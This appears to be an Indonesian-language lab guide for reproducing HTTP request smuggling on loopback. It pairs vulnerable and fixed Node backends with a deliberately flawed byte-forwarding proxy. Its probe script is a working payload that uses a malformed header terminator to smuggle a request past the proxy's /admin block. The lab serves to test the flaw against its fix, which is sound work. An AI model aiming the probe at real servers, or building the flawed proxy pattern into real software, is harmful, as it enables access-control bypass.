# Lab smuggle23167

Lab minimal: backend rentan + backend fixed + front byte-forwarding. Semua di loopback.
Port dipakai: `8886` rentan, `8887` fixed, `8895` front, `8896` front-kontrol (8888 bisa terpakai proses lain).

## 1. Backend (lab.js)

```javascript
const express = require('express');
const http = require('http');
const app = express();
const PORT = process.env.PORT || 8989;
app.use((req, res, next) => { console.log(`IN ${req.method} ${req.url}`); next(); });
app.get('/', (req, res) => res.send('PUBLIC / ok\n'));
app.get('/admin', (req, res) => res.send('ADMIN /admin secret=FLAG{smuggled_23167}\n'));
app.use((req, res) => res.status(404).send('Not Found\n'));
http.createServer(app).listen(PORT, () => console.log(`up ${process.version} :${PORT}`));
```

`Dockerfile` (rentan; ganti tag ke `node:22-alpine` untuk versi fixed):

```dockerfile
FROM node:20.11-alpine
WORKDIR /app
RUN npm i express@4 --silent
COPY lab.js /app/lab.js
EXPOSE 8989
CMD ["node","/app/lab.js"]
```

```bash
cd ~/.hermes/labs/smuggle23167
docker build -q -t smuggle23167:vuln .
docker run -d --name s23167-vuln -p 8886:8989 smuggle23167:vuln
sed 's/node:20.11-alpine/node:22-alpine/' Dockerfile > Dockerfile.fixed
docker build -q -f Dockerfile.fixed -t smuggle23167:fixed .
docker run -d --name s23167-fixed -p 8887:8989 smuggle23167:fixed
```

## 2. Front byte-forwarding (front.py)

Mem-parse header sampai `\r\n\r\n` (atau timeout 0,5 s) untuk menegakkan ACL `/admin`, lalu
meneruskan byte apa adanya ke upstream tanpa mem-parse sisa buffer.

```python
#!/usr/bin/env python3
import socket, threading, sys, os
LISTEN = int(os.environ.get("LISTEN", "8895"))
UP_HOST = os.environ.get("UP_HOST", "s23167-vuln")
UP_PORT = int(os.environ.get("UP_PORT", "8989"))

def pipe(a, b):
    try:
        while True:
            d = a.recv(4096)
            if not d: break
            b.sendall(d)
    except OSError:
        pass
    finally:
        try: b.shutdown(socket.SHUT_WR)
        except OSError: pass

def handle(c):
    buf = b""
    c.settimeout(0.5)
    while b"\r\n\r\n" not in buf:
        try:
            d = c.recv(4096)
        except socket.timeout:
            break
        if not d:
            c.close(); return
        buf += d
        if len(buf) > 65536: break
    c.settimeout(5)
    path = buf.split(b"\r\n\r\n", 1)[0].decode("latin1").split(" ")[1]
    if path == "/admin":
        c.sendall(b"HTTP/1.1 403 Forbidden\r\nContent-Length: 10\r\nConnection: close\r\n\r\nblocked :)")
        c.close(); return
    u = socket.create_connection((UP_HOST, UP_PORT), timeout=5)
    u.sendall(buf); u.shutdown(socket.SHUT_WR)
    pipe(u, c); u.close(); c.close()

s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", LISTEN)); s.listen(16)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
```

```bash
docker network create s23167net
docker network connect s23167net s23167-vuln
docker network connect s23167net s23167-fixed
docker run -d --name s23167-front --network s23167net -p 8895:8895 \
  -v $PWD/front.py:/app/front.py:ro -e UP_HOST=s23167-vuln python:3-alpine python /app/front.py
docker run -d --name s23167-frontfix --network s23167net -p 8896:8895 \
  -v $PWD/front.py:/app/front.py:ro -e UP_HOST=s23167-fixed python:3-alpine python /app/front.py
```

## 3. Probe (probe.py)

```python
import socket, sys
host, port = sys.argv[1], int(sys.argv[2]); path = sys.argv[3] if len(sys.argv) > 3 else "/admin"
p = (f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: keep-alive\r\n\rX"
     f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n").encode("latin1")
s = socket.create_connection((host, port), timeout=5); s.sendall(p)
d = b""
while True:
    c = s.recv(4096)
    if not c: break
    d += c
print(d.decode("latin1", "replace"))
print("--- status lines:", d.count(b"HTTP/1.1 "), "| FLAG present:", b"FLAG{" in d)
```

## 4. Pembersihan

```bash
docker rm -f s23167-front s23167-frontfix s23167-vuln s23167-fixed
docker network rm s23167net
docker rmi smuggle23167:vuln smuggle23167:fixed
```
